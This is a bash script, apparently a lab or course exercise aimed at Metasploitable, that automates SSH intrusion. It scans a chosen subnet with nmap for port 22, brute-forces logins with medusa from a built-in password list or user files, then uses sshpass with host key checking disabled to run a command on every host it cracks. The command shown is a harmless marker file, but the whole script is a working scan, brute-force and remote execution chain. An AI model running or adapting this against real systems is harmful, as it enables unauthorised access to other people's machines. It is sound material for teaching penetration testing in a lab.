#!/bin/bash

#Declaring global variables so all functions can use it 
TARGET=""
SUMMARY_REPORT="summary.txt"


# ----CHECKING DEPENDENCIES----
echo "The following dependencies are needed for the program to work sucessfully: nmap, medusa, shpass" 
function verify_dependencies() {
	local dependencies=("nmap" "medusa" "sshpass")
	local missing_dependencies=()
	
	echo "Verifying Dependencies....."
	
	#loop through the dependencies array 
	for dependency in "${dependencies[@]}"; do
		# Check if the command exists by checking if the path to the program exists and redirects output away from the screen
		if ! command -v "$dependency" &> /dev/null; then 
			# if dependency is missing , adds it to the missing dependencies array / list
			missing_dependencies+=("$dependency")
		fi
	done
	
	# count the number of items in the array and confirms if its not equal to zero
	if [ ${#missing_dependencies[@]} -ne 0 ]; then 
		echo "Error: The following dependencies have not been installed yet"
		for md in "{missing_dependencies[@]}" ; do
			echo " - $md"
		done
		echo "Install them by running the command: sudo apt install ${missing_dependencies[*]}"
	fi
	
	echo "All dependencies found. Proceeding...."
	echo
}



# ----USER VALIDATION AND INPUT---
function Input_val() {
	echo "----TARGET DISCOVERY----"
	echo
	read -p "Enter the IP range or subnet you wish to scan: " USER_INPUT

	# Validating input
	valid_format='^([0-9]{1,3}\.){3}[0-9]{1,3}(/[0-9]{1,2}|-[0-9]{1,3})$'


	if [[ ! $USER_INPUT =~ $valid_format ]]; then # =~ operatoris used for regex matching 
		echo "Error: Invalid format. Use CIDR (10.0.0.0/24) or Range (10.0.0.0-255)."
		exit 1
	fi

	TARGET=$USER_INPUT
	echo "Valid format for IP range / subnet mask detected. Scanning $TARGET..."
	echo
}
	

# ----SCANNING----
function scan_ssh() {
	echo "----------------SCANNING-------------------"
	echo "Searching for active SSH services (port 22)"
	
	#scans only port 22 for hosts where the port is actually open and write the result to a file for later use 
	nmap -p 22 --open -oG - "$TARGET" | grep 'Up' | awk '{print $2}' > ssh_targets.txt
	
	# -s checks if the file is not empty
	if [ ! -s ssh_targets.txt ]; then 
		echo "No host actively running SSH service found."
	else
		echo "The following host(s) have SSH running:"
		cat ssh_targets.txt
	fi
	echo
}


# ----POST-EXPLOITATION AUTOMATION----

function run_remote_command() {
    local IP=$1
    local USER=$2
    local PASS=$3
    # Remote command to run
    local COMMAND="touch /tmp/audit_complete_$(date +%F)"

    echo "[+] Running PoC command on $IP..."

    # sshpass: Passes the password and runs command non-interactively
    # -o StrictHostKeyChecking=no: Bypasses the "Are you sure you want to connect" prompt
    # -o KexAlgorithms/MACs/HostKeyAlgorithms: The "Metasploitable Triple Fix" 
    # Legacy support for Metasploitable included in flags
    sshpass -p "$PASS" ssh -q -o "StrictHostKeyChecking=no" \
        -o "UserKnownHostsFile=/dev/null" \
        -o "KexAlgorithms=+diffie-hellman-group1-sha1" \
        -o "HostKeyAlgorithms=+ssh-rsa" \
        -o "MACs=hmac-sha1,hmac-md5" \
        -o "ConnectTimeout=5" "$USER@$IP" "$COMMAND"
    
    # Return the exit status of the SSH command (0 for success, non-zero for failure)
    return $?
}



# ----CREDENTIAL BRUTE FORCE----
BUILTIN_CRED_LIST=(
"mike:maryam" "Ali:Ali2456" "bob:rt456" "kali2768:abd456-}" "kali:kali1510" "msfadmin:msfadmin"
)

function cred_brute_force() {
	local TARGET_FILE="ssh_targets.txt"
	local TEMP_CREDS="temp_creds.txt"
	#clear summary report
	> "$SUMMARY_REPORT" 
	
	echo "------CREDENTIAL BRUTE FORCING------"
	echo "A) Use Built-in credential list"
	echo "B) Use user provided credential list"
	read -p  "Enter your choice (A/B): " OPTION
	echo 
	
	case $OPTION in
		A|a)
			echo "Exporting built-in list to $TEMP_CREDS...."
			# clears the file if it already exists 
			> "$TEMP_CREDS"
			
			# Loop through built-in array list 
			for cred in "${BUILTIN_CRED_LIST[@]}" ; do
				echo ":$cred" >> "$TEMP_CREDS"
			done
			
			while read -r raw_ip; do
                # Trim hidden whitespace that might break the connection
                ip=$(echo "$raw_ip" | xargs)
                [ -z "$ip" ] && continue
				
				echo
                echo "[*] Auditing $ip..."
                
				# -c for combined credentials 
				medusa -h "$ip" -C "$TEMP_CREDS" -M ssh -n 22 -t 1 -T 5 | while read -r line; do
					# Only act on lines that contain 'login:' (successful hits)
					if [[ "$line" == *"ACCOUNT FOUND"* ]]; then
						
						# Extract data using the labels as anchors
						# This captures the word immediately following 'host:', 'login:', and 'password:'
						host=$(echo "$line" | awk -F 'Host: ' '{print $2}' | awk '{print $1}')
						user=$(echo "$line" | awk -F 'User: ' '{print $2}' | awk '{print $1}')
						pass=$(echo "$line" | awk -F 'Password: ' '{print $2}' | awk '{print $1}')

						echo "[+] Valid Login Found: $user on $host"

						# pass extracted variables to run_remote_command function
						if run_remote_command "$host" "$user" "$pass"; then
							echo "$host | $user | SUCCESS" >> "$SUMMARY_REPORT"
						else
							echo "$host | $user | FAILED" >> "$SUMMARY_REPORT"
						fi
					fi
				done
			done < ssh_targets.txt
			;;	
		B|b)
			read -p "Enter file path for the username credential file : " USERNAME_CREDS
			read -p "Enter file path for the password credential file: " PASS_CREDS
			echo
			
			if [[ -f "$USERNAME_CREDS" && -f "$PASS_CREDS" ]]; then 
				cat "$USERNAME_CREDS" | tr -d '\r' | sed '/^$/d' > clean_users.txt
				cat "$PASS_CREDS" | tr -d '\r' | sed '/^$/d' > clean_pass.txt
				
				echo "Files found. Starting sequential Audit...."
				
				while read -r raw_ip; do
					# Trim hidden whitespace that might break the connection
					ip=$(echo "$raw_ip" | xargs)
					[ -z "$ip" ] && continue
					
					echo
					echo "[*] Auditing $ip..."
					
					# -U for username file -P for password file, -M for module 
					# -t 1: Only one connection at a time
					# -T 5: Wait 5 seconds between attempts to prevent CPU lockup
					medusa -h "$ip" -U clean_users.txt -P clean_pass.txt -M ssh -n 22 -t 1 -T 5 -L |  while read -r line; do
						#Only act on lines that contain 'ACCOUNT FOUND:' (successful hits)
						if [[ "$line" == *"ACCOUNT FOUND"* ]]; then
							
							# Extract data using the labels as anchors
							# This captures the word immediately following 'host:', 'login:', and 'password:'
							host=$(echo "$line" | awk -F 'Host: ' '{print $2}' | awk '{print $1}')
							user=$(echo "$line" | awk -F 'User: ' '{print $2}' | awk '{print $1}')
							pass=$(echo "$line" | awk -F 'Password: ' '{print $2}' | awk '{print $1}')

							echo "[+] Valid Login Found: $user on $host"

							# pass values to run_remote_command function
							if run_remote_command "$host" "$user" "$pass"; then
								echo "$host | $user | SUCCESS" >> "$SUMMARY_REPORT"
							else
								echo "$host | $user | FAILED" >> "$SUMMARY_REPORT"
							fi
						fi
					done
				done < ssh_targets.txt
			else
				echo  "Error: One or both of the files provided does not exist"
			fi
			;;
		*)
			echo "Invalid option selected"
		esac		
}


# ----REPORTING----
function show_report() {
    echo -e "\n==============================================="
    echo "                FINAL SCAN REPORT               "
    echo "==============================================="
    if [ ! -s "$SUMMARY_REPORT" ]; then
        echo "No successful accesses recorded."
    else
        printf "%-20s | %-12s | %-10s\n" "IP Address" "User" "Status"
        echo "-----------------------------------------------"
		while IFS="|" read -r ip user status; do
            printf "%-20s | %-12s | %-10s\n" "$(echo $ip | xargs)" "$(echo $user | xargs)" "$(echo $status | xargs)"
        done < "$SUMMARY_REPORT"
    fi
    echo "==============================================="
    
    rm -f ssh_targets.txt temp_creds.txt "$SUMMARY_REPORT"
}



# EXECUTION
verify_dependencies 			# Verifies that needed dependencies are installed 
Input_val 						# Get IP address(es) 
scan_ssh						# Find targets with ssh service running
cred_brute_force				# Online brute forcing and remote command
show_report						# Display report summary
